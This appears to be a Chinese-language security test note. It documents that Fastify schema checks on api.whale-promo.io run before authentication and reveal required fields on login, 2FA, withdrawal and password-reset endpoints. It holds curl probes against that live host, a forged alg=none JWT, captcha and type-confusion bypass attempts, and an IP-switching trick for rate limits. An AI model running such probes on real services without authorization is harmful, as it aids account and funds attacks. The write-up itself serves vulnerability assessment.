# whale-promo.io api.whale-promo.io —— 鉴权前 Fastify schema 契约泄漏（登录 / 2FA / 提现取消 / 密码重置）

## 结论
Fastify 的 body schema 校验先于鉴权中间件执行，匿名（无账号、无 Cookie、无 X-Device）空体请求即可读出必填字段。
端点与契约：

| 端点 | schema 必填字段（按报错顺序） | schema 通过后运行期 |
|---|---|---|
| POST /auth/sign-in | identifier → password → captchaToken | 401 Unauthorized |
| POST /auth/totp-confirm | preAuthToken → totpCode | 401 Invalid pre authentication token |
| POST /withdraw/cancel | withdrawalId | 401 without device → 401 without lang → 401 Unauthorized |
| POST /auth/reset-password | identifier → captchaToken | 401 Unauthorized；随后同 IP 429 TooManyRequests |
| POST /auth/change-password | oldPassword → newPassword | 401 Unauthorized（需会话） |

## 复现（串行，间隔 1.2~3s）
```bash
B=https://api.whale-promo.io
H1='Content-Type: application/json'
# 登录契约三步
curl -s -X POST "$B/auth/sign-in" -H "$H1" -d '{}'                                  # 400 required identifier
curl -s -X POST "$B/auth/sign-in" -H "$H1" -d '{"identifier":"a"}'                  # 400 required password
curl -s -X POST "$B/auth/sign-in" -H "$H1" -d '{"identifier":"a","password":"b"}'   # 400 required captchaToken
# 运行期 captcha 强制：假 token/类型变体一律 401
curl -s -X POST "$B/auth/sign-in" -H "$H1" -H 'X-Device: WEB' -H 'X-Lang: en' \
  -d '{"identifier":"a","password":"b","captchaToken":"P1_FAKE"}'                    # 401 Unauthorized
# 2FA
curl -s -X POST "$B/auth/totp-confirm" -H "$H1" -d '{}'                             # 400 required preAuthToken
curl -s -X POST "$B/auth/totp-confirm" -H "$H1" \
  -d '{"preAuthToken":"eyJhbGciOiJub25lIn0.eyJzdWIiOiIxIn0.","totpCode":"000000"}'  # 401 Invalid pre authentication token
# 提现取消
curl -s -X POST "$B/withdraw/cancel" -H "$H1" -d '{}'                               # 400 required withdrawalId
curl -s -X POST "$B/withdraw/cancel" -H "$H1" -d '{"withdrawalId":"1"}'             # 401 without device
# 密码重置 / 修改密码（同根因）
curl -s -X POST "$B/auth/reset-password" -H "$H1" -d '{}'                           # 400 required identifier
curl -s -X POST "$B/auth/change-password" -H "$H1" -d '{}'                          # 400 required oldPassword
# 阴性对照
curl -s -X POST "$B/affiliate/withdrawal" -H "$H1" -d '{}'                          # 401 Unauthorized without device
curl -s -X POST "$B/auth/logout" -H "$H1" -d '{}'                                   # 404 Route ... not found
```

## 判据
- 400 的 message 带 `body must have required property '<字段>'` → schema 在 auth 之前，字段名可信。
- 补齐字段后变 401/403/404（路由不存在）→ 说明是"校验后鉴权"，即信息泄露而非越权。
- 对照组路由返回 401 而非 400 → 排除"所有 POST 都返回同一 400"的假阳性。

## 可利用性边界（实测证否，勿重复投入）
- **密码登录分支同样强制 captcha**：{identifier,password} 必填 captchaToken；X-Device 取 WEB/IOS/ANDROID/TG/APP/DESKTOP/MOBILE 缺 token 均 400；captchaToken 取 ""/null/true/123/["P1_x"]/伪造 P1_FAKE 全部统一 401。
- **无用户枚举**：identifier 用真实昵称/随机邮箱/admin 全部同一 401，无文案/状态码/稳定耗时差分；sign-in 不触发 429 但无法进入凭证校验。
- **类型混淆/mass-assignment 无效**：identifier/password 为对象→400 must be string（coerceTypes 生效，数组被强转字符串）；注入 totpCode/totpEnabled/role/userId 仍 401。
- **preAuthToken 不可伪造**：alg=none JWT 返回 401 Invalid pre authentication token；无有效样本无法离线爆破。
- **withdraw/cancel 无越权**：schema→device→lang→session 逐级 401，假 Bearer 无效。
- **reset-password 限速**：同 IP 第 1 次 401，随后即使换 identifier 也 429 TooManyRequests（约 1 次/窗口）；换出口首包恢复 401 再 429；6 位码暴力不可行。
- 结论：纯信息泄露（low），不能换取会话/凭据/资金权限。

## 适用与提示
- 同类 Fastify+ajv 目标若看到 `body must have required property`，可据此零凭证测绘端点契约；但要区分"schema 先于 auth"（400→401）与"auth 先于 schema"（直接 401）。
- 通过代理访问可能落到不同边缘，判据需在同一出口下复测；频率过高会 429。
- 契约字段可对照前端 JS 交叉验证，但不要拿 400 当漏洞升级依据。